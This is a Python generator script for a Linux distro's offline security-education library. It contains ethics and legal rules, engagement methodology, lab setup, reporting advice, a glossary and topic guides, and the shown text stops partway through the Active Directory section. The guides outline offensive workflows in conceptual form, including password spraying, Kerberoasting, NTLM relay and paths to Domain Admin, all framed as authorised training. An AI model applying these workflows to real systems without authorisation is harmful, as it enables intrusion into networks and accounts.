#!/usr/bin/env python3
"""Generate monodot's security-education content from one source of truth.

Emits, into <out>/ (plain-text ".txt" files you can open in any editor — Kate,
KWrite, nano — hence "notepad format"; no markdown, no pager required):

  START-HERE.txt        how the material is organised and how to read it.
  METHODOLOGY.txt       the shape of a real engagement, phase by phase.
  LEGAL-AND-ETHICS.txt  the law and the rules of the road. Read it first.
  LAB-SETUP.txt         how to build a safe, legal practice lab.
  REPORTING.txt         how to turn findings into a report people can act on.
  GLOSSARY.txt          the vocabulary, defined plainly.
  LEARNING-PATH.txt     an ordered route from zero to competent.
  guides/<topic>.txt    one guide per topic: concepts, workflow, defence, tools.
                        NO per-tool how-to here (that lives in tools/).
  tools/<tool>.txt      one file per tool: how to use THAT tool, with examples.
  packages.txt          the pacman package list the ISO installs.
  index.json            topic/tool index the `monodot-sec` program reads.

Run:  python3 gen_sec.py <out_dir>
Guard: every tool named in a topic must have a TOOLS entry, and vice versa;
every tool's package is checked against the ISO's package list at build time.
"""
import json
import os
import sys
import textwrap

WIDTH = 78

BANNER = """\
================================================================================
  monodot security tools  —  AUTHORISED TESTING ONLY
--------------------------------------------------------------------------------
  These tools are for learning, for your own systems, for lab targets you own,
  and for engagements you have WRITTEN permission to test. Scanning, accessing
  or attacking systems you do not own or lack permission to test is illegal in
  most countries (e.g. the US CFAA, the UK Computer Misuse Act) and can end in
  prosecution. You are responsible for what you run. When in doubt, stop.

  Safe places to practise: your own VMs, scanme.nmap.org (Nmap's public target),
  HackTheBox, TryHackMe, PortSwigger Web Security Academy, OWASP Juice Shop,
  VulnHub, picoCTF, and the DVWA / Metasploitable VMs.
================================================================================"""

ETHICS = """\
THE RULES OF THE ROAD — READ THIS BEFORE YOU RUN ANYTHING

Everything in monodot's security edition is dual-use. The same port scanner that
maps your own lab maps someone else's bank. The law and your conscience, not the
tool, decide which one you are doing. These rules keep you on the right side.

1. PERMISSION IN WRITING, EVERY TIME.
   You may test a system only when one of these is true:
     - you own it (your own machine, your own VM, your own home network); or
     - you have explicit, written authorisation from the owner that names the
       systems, the dates, and what you are allowed to do (the "scope"); or
     - it is a service that publicly and explicitly invites testing
       (scanme.nmap.org, a bug-bounty program within its stated rules, a
       training lab like HackTheBox or TryHackMe).
   A verbal "sure, go ahead" is not enough. "I could get permission" is not
   permission. If you cannot point to the authorisation, you do not have it.

2. STAY INSIDE THE SCOPE.
   The authorisation names specific hosts, ranges, apps or accounts. Everything
   else — the next IP along, the parent company, a third-party login provider,
   a cloud tenant you can reach but was not listed — is out of scope and off
   limits. Reaching further "because you could" is the line between a test and
   an intrusion.

3. THE LAW DOES NOT CARE THAT IT WAS EASY.
   An open door is still not an invitation to enter. "The port was open",
   "the password was 'password'", "it was on the internet" are not defences.
   Unauthorised access is unauthorised whether it took a zero-day or a guess.

4. DO NO HARM.
   Prefer the least intrusive check that answers the question. Do not run
   denial-of-service, destructive exploits, or mass-exploitation on systems you
   do not own. Watch the load you put on a target; a scan that knocks over a
   production box is a bad day for everyone and may itself be a crime.

5. PROTECT WHAT YOU FIND.
   Data you access during an authorised test — credentials, personal data,
   business secrets — belongs to the client, not to you. Store it encrypted,
   share it only through agreed channels, and destroy it when the engagement
   ends. Never keep "trophies".

6. REPORT, DON'T EXPLOIT.
   The goal of a legitimate test is a report that lets the owner fix the
   problem. If you find a serious flaw outside an engagement (responsible
   disclosure), tell the owner privately and give them time to fix it before
   you tell anyone else. Do not sell it, use it, or post it.

7. WIRETAP LAW IS REAL.
   Capturing other people's network traffic, Wi-Fi handshakes, or phone data
   without authorisation is interception — a serious offence in its own right,
   separate from any "hacking" law. Your own lab only.

8. WHEN IN DOUBT, STOP AND ASK.
   If you are not sure whether something is in scope, legal, or safe: stop. Ask
   the client, ask a mentor, re-read the authorisation. The cost of asking is a
   few minutes. The cost of guessing wrong can be your career or your freedom.

Relevant laws include the US Computer Fraud and Abuse Act (CFAA), the UK
Computer Misuse Act 1990, the EU Directive 2013/40 and each member state's
implementation, Germany's Section 202a-c StGB, and similar statutes almost
everywhere. Penalties include fines and imprisonment. None of this is legal
advice; if you test professionally, get a contract reviewed by a lawyer and
carry insurance.

monodot ships these tools to teach defence through understanding offence. Use
that knowledge to protect systems — yours and other people's. That is the job.
"""

# ---------------------------------------------------------------- standalone docs
# slug -> (filename, title, body text). Surfaced by `monodot-sec <slug>`.
DOCS = {
    "start": ("START-HERE.txt", "monodot security — start here", """\
Welcome. monodot's security edition is a curated, offline library of penetration-testing and defensive tools, wrapped in documentation that explains not just
which button to press but why, when, and whether you are allowed to.

HOW THIS MATERIAL IS ORGANISED

  The knowledge is split in two on purpose:

    GUIDES  (guides/<topic>.txt) teach a *topic* — what it is, the mental model,
            the workflow, how defenders stop it, the mistakes beginners make,
            and which tools belong to it. A guide never tells you the exact
            command to type. It tells you how to think.

    TOOLS   (tools/<tool>.txt) teach a *single tool* — what it does and a set of
            worked example commands you can adapt. A tool page assumes you have
            read the guide for its topic.

  Read the guide first to understand the phase; open the tool page when you are
  ready to act. This split is deliberate: tools change, techniques last.

THE SEVEN DOCUMENTS TO READ IN ORDER

  1. LEGAL-AND-ETHICS.txt  — the rules. Non-negotiable. Read it before anything.
  2. LAB-SETUP.txt         — build a place where it is legal to practise.
  3. METHODOLOGY.txt       — how a whole engagement fits together.
  4. The topic GUIDES      — in roughly the order of an engagement (see below).
  5. Tool pages            — as you need them.
  6. REPORTING.txt         — because an unreported finding is worthless.
  7. GLOSSARY.txt          — whenever a word is unfamiliar.

  LEARNING-PATH.txt lays out a longer, ordered route if you are starting cold.

READING ON THE DESKTOP OR THE TERMINAL

  Every document is a plain .txt file. On the monodot desktop, open the
  "Security Guides" folder on your desktop (~/Desktop/Security Guides) and
  double-click any file — it opens in the Kate / KWrite editor. The originals
  stay in /usr/share/monodot-sec if you edit or delete the copy.

  From a terminal, the `monodot-sec` program browses the same content:

    monodot-sec                     this overview
    monodot-sec topics              the list of topics
    monodot-sec guide recon         read a topic guide
    monodot-sec tool nmap           read a tool page
    monodot-sec search hash         find a topic or tool by keyword
    monodot-sec methodology         read a standalone document (start, legal,
                                    lab, reporting, glossary, learning-path)
    monodot-sec ethics              the rules of the road

THE ONE RULE

  Only against systems you own or have written permission to test. Everything
  in here assumes you have already satisfied that rule. If you have not, close
  the laptop. See LEGAL-AND-ETHICS.txt.
"""),

    "methodology": ("METHODOLOGY.txt", "The shape of an engagement", """\
A penetration test is not "run tools until something breaks". It is a disciplined
process with phases, each feeding the next. Whether the scope is one web app or a
whole enterprise, the shape is the same. Knowing the shape stops you flailing.

PHASE 0 — AUTHORISATION AND SCOPING (before any packet)
  Agree, in writing, exactly what you may test, when, from where, and what is off
  limits. Agree what happens if you find something critical mid-test, and who to
  call. Agree the "rules of engagement": no DoS, business hours only, no social
  engineering of staff unless named, and so on. This document is your shield.
  Without it, stop. See LEGAL-AND-ETHICS.txt.

PHASE 1 — RECONNAISSANCE (passive first, then active)
  Learn what exists. Passive recon reads public data — DNS, certificates, WHOIS,
  search engines, leaked credentials — without touching the target. Active recon
  then probes directly: live hosts, open ports, running services and versions.
  Most of the value of a test is created here. Enumerate patiently; the exploit
  phase is usually short and boring if recon was good.
  Topics: osint, recon.

PHASE 2 — ENUMERATION AND VULNERABILITY ANALYSIS
  For each service you found, dig in: web apps, SMB shares, databases, mail,
  SNMP, LDAP. Map the application, find hidden content and parameters, pull user
  lists, identify versions and match them to known vulnerabilities. Decide which
  weaknesses are real and worth chasing. Scanners help here but lie often;
  confirm by hand.
  Topics: web, recon, ad, passwords.

PHASE 3 — EXPLOITATION (the small, careful step)
  Turn one confirmed weakness into access. Understand the exploit before you run
  it — a borrowed script you do not understand can wipe the target. Stay in
  scope, take the least destructive path, and record exactly what you did so it
  can be undone and reproduced.
  Topics: exploitation, web, passwords, wireless, network.

PHASE 4 — POST-EXPLOITATION (what the access is worth)
  Access is only interesting for what it proves. Carefully establish what you can
  now reach and read, escalate privilege where the scope allows, and map how far
  an attacker could go — lateral movement, domain takeover, data exposure. This
  is where business risk becomes concrete. Loot only what you need to prove the
  point; never hoard data.
  Topics: privesc, ad, exploitation.

PHASE 5 — ANALYSIS AND REPORTING (the only deliverable that matters)
  A finding nobody can act on is worthless. Write up each issue with its risk,
  the evidence, the exact reproduction steps, and a concrete fix. Rank by real
  business impact, not by how clever the exploit was. The report is the product;
  everything before it was preparation. See REPORTING.txt.

PHASE 6 — CLEAN-UP AND RE-TEST
  Remove any tools, accounts, shells or files you left behind. Hand back or
  destroy client data. When the client has fixed the issues, re-test to confirm
  the fixes actually work.

A NOTE ON CTFs AND LABS
  Capture-the-flag events and training labs compress this into "find the flag",
  which is great for skills but skips scoping, impact analysis and reporting —
  the parts that make the job a profession. Practise those too.

THE DEFENDER'S MIRROR
  Every phase above has a defensive twin: asset inventory and attack-surface
  reduction mirror recon; patching and hardening mirror vuln analysis; detection
  and logging mirror exploitation; segmentation and least-privilege mirror
  post-exploitation. The defence topic ties these together. Offence is only
  worth learning because it makes you a better defender.
"""),

    "legal": ("LEGAL-AND-ETHICS.txt", "Legal and ethics", ETHICS),

    "lab": ("LAB-SETUP.txt", "Build a safe, legal practice lab", """\
You cannot get good without practising, and you may not practise on systems you
do not own. The answer is a lab: targets that are yours, isolated from everything
else, that you are completely free to break. Build one before you touch a real
engagement.

THE GOLDEN RULE OF THE LAB
  The lab must not be able to reach anything you do not own — not your home
  network, not the internet-facing side of your router, nothing. Attacks leak.
  A misfired scan or a worm test that escapes the lab is exactly the crime you
  are trying to avoid. Isolate hard.

OPTION A — A VIRTUAL LAB ON ONE MACHINE (recommended start)
  monodot runs VMs well. Use any hypervisor (virt-manager/QEMU/KVM is built in).

    1. Create an "isolated" or "host-only" virtual network with NO NAT and NO
       bridge to your real LAN. Every lab VM goes on that network only.
    2. Add an attacker VM: a second monodot install, or Kali, on that network.
    3. Add deliberately vulnerable target VMs (see below).
    4. Snapshot every VM clean before you start, so you can roll back in seconds.

  Deliberately vulnerable targets to drop in:
    - Metasploitable 2 / 3   — a whole vulnerable Linux/Windows box.
    - OWASP Juice Shop       — a modern vulnerable web app (Node).
    - DVWA                   — Damn Vulnerable Web App (classic PHP).
    - OWASP WebGoat          — guided web-app lessons.
    - VulnHub images         — hundreds of free boot-to-root VMs.
    - Windows eval ISOs + a small Active Directory you build yourself, for the
      `ad` topic (see GOAD — "Game of Active Directory" — for a ready lab).

OPTION B — HOSTED LABS (no setup, legal by design)
  These are explicitly built and licensed for you to attack. You are allowed.
    - TryHackMe            — beginner-friendly, guided rooms.
    - HackTheBox           — machines and a full pro-lab track.
    - PortSwigger Web Security Academy — the best free web-app training anywhere.
    - pwn.college, picoCTF, OverTheWire — fundamentals and CTF skills.

OPTION C — ONE PUBLIC TARGET YOU MAY SCAN
    - scanme.nmap.org — Nmap's own host, provided for you to practise scanning.
      Be gentle; it is shared by the whole world. Nothing else on the internet
      is fair game without written permission.

WIRELESS AND HARDWARE LABS
  For the `wireless` topic you need your OWN access point and your OWN client,
  on their own SSID, and a Wi-Fi adapter that supports monitor mode. Capturing
  or de-authing anyone else's network — including a neighbour's, including "just
  to test" — is interception and is illegal. Buy a cheap travel router and test
  that.

HYGIENE
  - Keep attacker tools and loot on the attacker VM, not your daily desktop.
  - Treat malware samples as live: analyse them only in an isolated VM with no
    network and no shared folders, and revert the snapshot afterwards.
  - Label everything. "Which network was this again?" is how leaks happen.

Once the lab exists and is isolated, you have a place where the only rule is
"don't break anything you'll miss". Go wild there.
"""),

    "reporting": ("REPORTING.txt", "Turning findings into a report", """\
The report is the product. A client does not pay for a shell on a box; they pay
for a document that tells them what is wrong, how bad it is, and how to fix it.
A brilliant exploit with a useless write-up is a failed engagement.

STRUCTURE OF A GOOD REPORT

  1. EXECUTIVE SUMMARY (one page, for non-technical leaders)
     What you tested, the overall risk in plain language, the three or four
     things that matter most, and whether the business should be worried. No
     jargon. A busy director reads only this page — make it count.

  2. SCOPE AND METHODOLOGY
     Exactly what was in and out of scope, the dates, the approach, and any
     limitations (time, access, systems that were down). This frames the
     findings honestly and protects both sides.

  3. FINDINGS (the body), one entry per issue:
       - Title: short and specific ("Unauthenticated SQL injection in /search").
       - Severity: Critical / High / Medium / Low / Info, with a rationale.
         Base it on real business impact x likelihood, not on how fun it was.
         CVSS gives you a defensible number; judgement sets the final rating.
       - Affected systems: precise hosts, URLs, parameters, accounts.
       - Description: what the flaw is, in terms the owner's engineers get.
       - Evidence: the request/response, the screenshot, the command output —
         enough to prove it is real, with secrets redacted.
       - Reproduction: numbered steps so their team can see it for themselves.
       - Impact: what an attacker gains. Tie it to data, money, or downtime.
       - Remediation: a concrete, actionable fix — the patch, the config, the
         code change — not "apply best practices".

  4. APPENDICES
     Tool output, full host/port lists, and anything too long for the body.

WRITING THAT GETS FIXES MADE

  - Rank ruthlessly. If everything is "High", nothing is. Lead with what would
    hurt the business most.
  - Separate the finding from the exploit. The owner needs to understand the
    weakness even if they never read the payload.
  - Be specific in remediation. "Validate input" helps nobody; "use parameterised
    queries in search.php line 42, see <link>" gets fixed on Monday.
  - Redact what you prove. Show enough of a captured password or record to prove
    access, never the whole thing.
  - Write for the person who has to fix it, and the person who has to pay for it,
    in different sections. Both are your audience.
  - Keep a clean evidence trail as you go — timestamps, commands, outputs. Do not
    reconstruct it from memory the night before the report is due.

RETEST AND CLOSE-OUT
  Offer a retest after fixes. A finding marked "resolved — verified on <date>"
  is worth far more to a client than your original discovery, and it is how you
  earn the next engagement.

For a CTF or a lab, write a short version of this for yourself anyway. The
discipline of explaining a finding clearly is most of what separates someone who
"got the flag" from someone who can do the job.
"""),

    "glossary": ("GLOSSARY.txt", "Glossary", """\
Plain definitions of the vocabulary used across these guides. When a word is
unfamiliar, look here first.

0day / zero-day      A vulnerability with no patch available yet; by extension,
                     an exploit for it.
Active Directory (AD) Microsoft's directory service: the database of users,
                     computers and policy that runs most corporate Windows
                     networks. Compromising it usually means owning the network.
Attack surface       The sum of all points where an attacker could try to get
                     in: open ports, web endpoints, inputs, people.
Backdoor             A hidden way back into a system the owner did not intend.
Brute force          Trying every possibility (passwords, PINs, paths) until one
                     works. Slow; defeated by rate limits and lockouts.
Buffer overflow      Writing past the end of a memory buffer to corrupt a program
                     and, classically, take control of it.
C2 / command & control The channel an attacker uses to control compromised
                     machines.
CVE                  "Common Vulnerabilities and Exposures" — a public ID for a
                     specific known vulnerability, e.g. CVE-2021-44228.
CVSS                 A scoring system (0-10) for how severe a vulnerability is.
Enumeration          The patient listing of everything a target exposes — users,
                     shares, versions, endpoints. The heart of a test.
Exploit              Code or a technique that turns a vulnerability into an
                     effect (access, crash, data).
Fingerprinting       Identifying exactly what software/version a service runs.
Fuzzing              Throwing many malformed or varied inputs at something to see
                     what breaks or behaves oddly.
Hash                 A one-way fingerprint of data. Passwords are stored as
                     hashes; "cracking" means finding an input that hashes to a
                     stolen value.
Hardening            Configuring a system to shrink its attack surface and resist
                     attack: patching, disabling services, least privilege.
Lateral movement     Moving from one compromised machine to others inside a
                     network.
Least privilege      Giving each user/process only the access it actually needs —
                     the single most effective defensive principle.
MITM (man-in-the-middle) Sitting between two parties to read or alter their
                     traffic.
Payload              The part of an attack that does the intended thing once a
                     vulnerability is triggered (e.g. a reverse shell).
Pivot                Using a compromised machine as a stepping stone to reach
                     networks you could not reach directly.
Post-exploitation    Everything you do after getting access: loot, escalate,
                     move, and measure impact.
Privilege escalation Going from limited access to higher access (user -> root/
                     admin/SYSTEM), "privesc" for short.
Proxy (intercepting) A tool that sits between your browser and a web app so you
                     can read, change and replay every request (e.g. ZAP).
Reverse shell        A shell where the target connects out to you, dodging
                     inbound firewalls.
Reconnaissance       Information gathering about a target; "recon".
Rootkit              Malware that hides itself and maintains privileged access.
Scope                The explicit list of what you are authorised to test.
Shell                Interactive command access to a machine.
Social engineering   Attacking people rather than machines: phishing, pretexting.
TTP                  "Tactics, techniques and procedures" — how a given attacker
                     operates. The MITRE ATT&CK framework catalogues these.
Vulnerability        A weakness that could be exploited.
Wordlist             A file of candidate passwords/paths/names used by guessing
                     tools. SecLists is the standard collection.
XSS                  Cross-site scripting: getting a web app to run attacker
                     JavaScript in another user's browser.
SQLi                 SQL injection: getting a web app to run attacker SQL against
                     its database.
"""),

    "learning-path": ("LEARNING-PATH.txt", "A route from zero to competent", """\
If you are starting cold, "here are 120 tools" is overwhelming. This is an ordered
route. Do not rush it; depth beats breadth. Each step assumes the one before.

STEP 0 — GROUND RULES
  Read LEGAL-AND-ETHICS.txt and build a lab (LAB-SETUP.txt). Do not skip. You
  cannot practise most of this legally without a lab, and you must not try.

STEP 1 — THE TERMINAL AND THE NETWORK
  Get fluent on the Linux command line. Understand TCP/IP, ports, DNS, HTTP, and
  what a client/server actually exchange. Capture your own traffic with Wireshark
  and watch a web request happen. Without this, every tool is a magic box.
  Guides: network. Tools: wireshark, tcpdump, dig, netcat.

STEP 2 — RECON AND ENUMERATION
  Learn to map a target thoroughly before touching it. This is the highest-value
  skill in the whole field and the one beginners rush. Scan your lab, read every
  result, enumerate every service.
  Guides: recon, osint. Tools: nmap, rustscan, whatweb, enum4linux-ng, amass.

STEP 3 — WEB APPLICATIONS
  The web is the biggest attack surface. Work through the PortSwigger Academy
  end to end — it is free and excellent. Learn an intercepting proxy cold. Do
  SQLi and XSS by hand before you touch an automated scanner.
  Guides: web. Tools: zaproxy, ffuf, sqlmap, nuclei.

STEP 4 — PASSWORDS AND CREDENTIALS
  Understand hashing, then cracking, then why good wordlists beat brute force.
  Crack hashes you generated yourself.
  Guides: passwords. Tools: hashcat, john, hashid, hydra, seclists.

STEP 5 — EXPLOITATION AND PRIVILEGE ESCALATION
  Now turn a finding into access, and limited access into full control. Work
  Metasploitable and easy HackTheBox/TryHackMe boxes. Learn local enumeration
  for privesc — it is mostly enumeration, again.
  Guides: exploitation, privesc. Tools: metasploit, searchsploit, peass, pspy.

STEP 6 — WINDOWS AND ACTIVE DIRECTORY
  Most real corporate networks are Windows/AD. Build a small AD lab (GOAD) and
  learn the standard attack chains. This is where a lot of real-world work is.
  Guides: ad. Tools: netexec, impacket, bloodhound-python, responder, kerbrute.

STEP 7 — SPECIALISE
  Pick the branches that interest you and go deep:
    - Reverse engineering & exploit dev — guides: reversing, ctf.
    - Wireless — guide: wireless (your own AP only).
    - Mobile — guide: mobile.
    - Forensics & incident response — guides: forensics, stego.
  Do CTFs (picoCTF, HackTheBox) to sharpen fast.

STEP 8 — BECOME A DEFENDER
  Turn all of it around. Harden your own machines, write detection rules, read
  logs, and understand how everything you learned to do would look to a blue
  team. This is where the knowledge becomes a career instead of a party trick.
  Guide: defense. Tools: lynis, suricata, yara, osquery, chainsaw.

THROUGHOUT
  - Keep notes. Your future self will thank you.
  - Write up every box you solve as if it were a client report (REPORTING.txt).
  - Learn to read documentation and source, not just run tools.
  - Certifications (eJPT -> OSCP and beyond) can structure the journey, but the
    lab hours are what actually teach you.
"""),
}
# ---------------------------------------------------------------- topics (ordered)
# Each topic is a dict:
#   title     short human title
#   intro     1-2 paragraphs: what it is and why it matters
#   concepts  [(term, explanation)] the mental model you need
#   workflow  ordered steps of how the phase is actually done
#   defense   how a defender stops / detects this (offence informs defence)
#   pitfalls  mistakes beginners make
#   practice  where to practise this specific topic, legally
#   tools     tool names, in a sensible order (each must exist in TOOLS)
TOPICS = {
    "osint": dict(
        title="OSINT & footprinting",
        intro=(
            "Open-source intelligence (OSINT) is everything you can learn about a target from "
            "public sources without sending it a single packet: DNS and certificate records, "
            "WHOIS, search engines, code repositories, breach dumps, social media and company "
            "filings. It is the quietest phase and often the most productive — organisations "
            "leak subdomains, employee names, email formats, credentials and internal hostnames "
            "all over the public internet.\n\n"
            "Because it touches only third-party data, careless OSINT can still cross legal and "
            "ethical lines (scraping, accessing breach data, pretexting). Gather what is openly "
            "published; do not log in anywhere you should not."),
        concepts=[
            ("Passive vs active", "OSINT is passive — you never touch the target. The moment you "
             "resolve-and-connect, you have crossed into active recon (the recon topic)."),
            ("Attack surface", "The goal is to enumerate every name, host and account the "
             "organisation exposes, so later phases have a complete map."),
            ("Email format & people", "Names + a guessed email pattern (first.last@) feed "
             "password spraying and phishing in authorised engagements."),
            ("Data hygiene", "Breach-dump and personal data carry legal weight (GDPR and "
             "equivalents). Handle only what the engagement authorises, store it encrypted."),
        ],
        workflow=[
            "Fix the scope: which domains, brands and people are in bounds.",
            "Map names passively (whois, dig, amass, subfinder, theHarvester).",
            "Profile the organisation and its people (spiderfoot, recon-ng, sherlock).",
            "Harvest emails, hostnames and tech mentions (theHarvester, exiftool on docs).",
            "Feed the results into active recon — never attack from OSINT alone.",
        ],
        defense=[
            "Know your own footprint: run the same tools against yourself regularly.",
            "Minimise what DNS, certificates and job ads reveal about internal names.",
            "Scrub metadata from published documents (exiftool) before release.",
            "Train staff on what they post; monitor for leaked credentials in breaches.",
        ],
        pitfalls=[
            "Logging into accounts or 'just checking' a portal — that is no longer passive.",
            "Treating breach data as a toy; it is personal data with legal weight.",
            "Collecting noise. Capture what drives later phases, not everything that exists.",
        ],
        practice=["Footprint your own domain and name.", "Try the Recon-ng and OSINT rooms on "
                  "TryHackMe.", "Read your own certificate-transparency logs at crt.sh."],
        tools=["theharvester", "recon-ng", "spiderfoot", "sherlock", "amass", "subfinder",
               "whois", "dig", "exiftool"],
    ),
    "recon": (dict(
        title="Reconnaissance & enumeration",
        intro=(
            "Recon is finding out what a target exposes before you touch it in anger: which "
            "hosts, ports, services, versions, subdomains, shares and users exist. It is the "
            "largest and most valuable phase — most of a real engagement is careful enumeration, "
            "not exploitation. Passive recon reads public data (DNS, WHOIS, certificates) without "
            "sending traffic to the target; active recon probes the target directly.\n\n"
            "The discipline here is completeness. The vulnerability you miss is almost always on "
            "the host or port you did not bother to enumerate."),
        concepts=[
            ("Host discovery", "First find which addresses are alive, then scan those — scanning "
             "dead space wastes time and noise budget."),
            ("Ports & services", "An open port is a door; the service and version behind it is "
             "the lock. You need both: a port number means little without the service."),
            ("Service enumeration", "Each protocol (HTTP, SMB, SNMP, LDAP, SMTP, DNS) has its own "
             "enumeration — users, shares, records, config. This is where findings come from."),
            ("Noise vs stealth", "Faster scans are louder. Match your timing to the rules of "
             "engagement; on a real network, blunt scanning trips every alarm."),
        ],
        workflow=[
            "Scope first — know exactly what you are allowed to touch.",
            "Passive: map names and infrastructure (whois, dig, subfinder, amass).",
            "Active: find live hosts and open ports (nmap, masscan, rustscan).",
            "Enumerate each service deeply (whatweb, smbclient, enum4linux-ng, snmp, smtp).",
            "Sweep the local segment too (arp-scan, netdiscover).",
            "Write everything down — recon output drives every later phase.",
        ],
        defense=[
            "Keep an accurate asset inventory — you cannot defend what you do not know you run.",
            "Close unused ports and retire forgotten hosts; attack surface is a choice.",
            "Rate-limit and alert on scanning; a port sweep is a cheap early-warning signal.",
            "Do not leak versions in banners where you can avoid it.",
        ],
        pitfalls=[
            "Scanning only the top ports and missing a service on a high port.",
            "Trusting a scanner's service guess instead of confirming the version by hand.",
            "Skipping UDP entirely — SNMP, DNS and TFTP live there.",
        ],
        practice=["nmap -sV scanme.nmap.org (allowed).", "Enumerate Metasploitable in your lab.",
                  "The 'Nmap' and 'Enumeration' rooms on TryHackMe."],
        tools=["nmap", "rustscan", "masscan", "amass", "subfinder", "dnsrecon", "dnsenum",
               "whois", "dig", "whatweb", "wafw00f", "enum4linux-ng", "nbtscan", "smbclient",
               "netcat", "arp-scan", "netdiscover", "onesixtyone", "net-snmp", "smtp-user-enum"],
    )),
    "web": dict(
        title="Web application testing",
        intro=(
            "Web apps are the most common attack surface. Testing them means mapping the app, "
            "finding hidden content and parameters, and probing inputs for flaws from the OWASP "
            "Top 10: injection (SQL, command), cross-site scripting, broken access control, "
            "authentication and session flaws, SSRF, and misconfiguration. An intercepting proxy "
            "sits between your browser and the app so you can read and change every request.\n\n"
            "The best web testers are methodical, not trigger-happy: they understand the app's "
            "logic, then attack the assumptions it makes about its inputs and its users."),
        concepts=[
            ("The intercepting proxy", "Your core tool. It lets you see and rewrite every request "
             "the browser sends — the foundation of nearly every web attack."),
            ("Content discovery", "Apps hide endpoints, old files, admin panels and parameters. "
             "Brute-forcing paths and parameters reveals what the UI never links to."),
            ("Injection", "When user input is mixed into SQL, a shell command, or HTML without "
             "being separated from code, the attacker can inject their own code (SQLi, command "
             "injection, XSS)."),
            ("Access control", "The most common serious bug: can user A reach user B's data or "
             "an admin function just by changing an ID or a URL?"),
            ("TLS matters", "Weak TLS and missing headers are real findings; check them too."),
        ],
        workflow=[
            "Map the app and its tech (whatweb, nuclei, a proxy like ZAP).",
            "Check the transport (sslscan, testssl.sh, sslyze).",
            "Discover hidden paths and files (gobuster, ffuf, feroxbuster, dirsearch).",
            "Find parameters, then test each input (arjun, sqlmap, dalfox/xsstrike, commix).",
            "Attack sessions and tokens (jwt-tool; the proxy for cookies and access control).",
            "For known stacks use a targeted scanner (wpscan for WordPress).",
            "Confirm every scanner hit by hand in the proxy — they produce false positives.",
        ],
        defense=[
            "Parameterise queries; never build SQL or shell strings from input.",
            "Encode output and set a strict Content-Security-Policy against XSS.",
            "Check authorisation on every request server-side, per object.",
            "Keep frameworks patched; set security headers and modern TLS.",
        ],
        pitfalls=[
            "Running a scanner and pasting its output as findings without confirming them.",
            "Hammering production with intrusive scans during business hours.",
            "Missing logic flaws because you only looked for the textbook injections.",
        ],
        practice=["PortSwigger Web Security Academy (free, the gold standard).",
                  "OWASP Juice Shop and DVWA in your lab.", "HackTheBox web challenges."],
        tools=["zaproxy", "sqlmap", "nikto", "nuclei", "gobuster", "ffuf", "feroxbuster",
               "dirsearch", "wpscan", "whatweb", "commix", "xsstrike", "dalfox", "arjun",
               "wfuzz", "jwt-tool", "mitmproxy", "sslscan", "testssl.sh", "sslyze"],
    ),
    "passwords": dict(
        title="Password & credential attacks",
        intro=(
            "Password attacks come in two shapes. Online attacks try logins against a live "
            "service (slow, noisy, lockout-prone). Offline attacks crack captured hashes on your "
            "own hardware (fast, silent) — this is where GPUs and good wordlists matter. Good "
            "wordlists and targeted rules beat raw brute force almost every time.\n\n"
            "Credentials are how most real breaches actually happen — not clever exploits, but a "
            "reused or guessable password. Understanding the attack is the fastest route to "
            "understanding why length, uniqueness and MFA are the defences that matter."),
        concepts=[
            ("Hashing", "Services store a one-way hash, not your password. Cracking means hashing "
             "guesses until one matches — you never 'reverse' a hash."),
            ("Online vs offline", "Online = against a live login (lockouts, logging, slow). "
             "Offline = against stolen hashes on your kit (fast, silent). Prefer offline."),
            ("Wordlists & rules", "A targeted list plus mutation rules (add a year, capitalise) "
             "beats brute force massively. SecLists is the standard collection."),
            ("Spraying", "One common password against many accounts avoids lockout — the modern "
             "way in, especially against Active Directory."),
        ],
        workflow=[
            "Identify the hash type before cracking (hashid).",
            "Build a target-specific wordlist (cewl from the site, crunch for patterns, seclists).",
            "Offline crack captured hashes (hashcat on GPU, john on CPU).",
            "Online, only where allowed and lockout-aware (hydra, medusa, ncrack).",
            "Report cracked passwords as a password-policy finding, never a trophy.",
        ],
        defense=[
            "Length over complexity; ban known-breached passwords; allow passphrases.",
            "Enforce MFA everywhere it matters — it defeats most credential attacks.",
            "Rate-limit and lock out online guessing; alert on spraying patterns.",
            "Store passwords with a slow, salted hash (bcrypt/argon2), never fast MD5/SHA1.",
        ],
        pitfalls=[
            "Brute-forcing online and locking out real users (or getting caught instantly).",
            "Cracking with a giant generic list instead of a small targeted one plus rules.",
            "Keeping cracked passwords after the engagement — destroy them.",
        ],
        practice=["Crack hashes you generated yourself.", "HackTheBox / TryHackMe password rooms.",
                  "Generate and crack a shadow file in your own lab VM."],
        tools=["hashcat", "john", "hashid", "hydra", "medusa", "ncrack", "cewl", "crunch",
               "seclists"],
    ),
    "ad": dict(
        title="Active Directory & Windows",
        intro=(
            "Active Directory (AD) is the database of users, computers and policy that runs most "
            "corporate Windows networks. In a real enterprise test, 'get domain admin' is usually "
            "the objective, and the path there is a well-trodden chain of enumeration, credential "
            "capture and abuse of AD's own features — not memory-corruption exploits.\n\n"
            "This is the single most employable branch of offensive security, because almost every "
            "organisation runs AD and almost every AD is misconfigured somewhere."),
        concepts=[
            ("Domain, DC, objects", "A domain is the unit of administration; Domain Controllers "
             "hold the database; users, computers and groups are objects with permissions."),
            ("Authentication", "Kerberos and NTLM. Their quirks (Kerberoasting, AS-REP roasting, "
             "NTLM relay) are abused constantly — these are features, not bugs."),
            ("Credential material", "Hashes, Kerberos tickets and cached secrets can be captured "
             "and reused ('pass-the-hash', 'pass-the-ticket') without the plaintext."),
            ("Attack paths", "BloodHound maps the graph of 'who can control whom' and finds the "
             "shortest path from your foothold to Domain Admin."),
        ],
        workflow=[
            "Enumerate the domain unauthenticated (enum4linux-ng, smbclient, netexec).",
            "Capture or spray a first credential (responder; password spraying; kerbrute).",
            "With a credential, enumerate deeply (netexec, ldapdomaindump, bloodhound-python).",
            "Map attack paths to Domain Admin (BloodHound graph).",
            "Abuse the path with protocol tooling (impacket, certipy), then shell in (evil-winrm).",
        ],
        defense=[
            "Tier admin accounts; never run DA on a workstation; use the protected-users group.",
            "Disable NTLM where possible; sign SMB/LDAP to stop relay.",
            "Hunt for Kerberoastable service accounts and give them long random passwords.",
            "Run BloodHound yourself and cut the dangerous edges before an attacker finds them.",
        ],
        pitfalls=[
            "Locking out the domain by spraying too fast against the lockout policy.",
            "Running loud tools without understanding the noise they make in event logs.",
            "Getting a foothold and not mapping paths — AD wins come from the graph, not luck.",
        ],
        practice=["Build GOAD ('Game of Active Directory') in your lab.",
                  "HackTheBox Pro Labs (Dante, etc.) and the AD TryHackMe path.",
                  "Windows evaluation ISOs are free for lab AD."],
        tools=["netexec", "enum4linux-ng", "smbclient", "smbmap", "responder", "kerbrute",
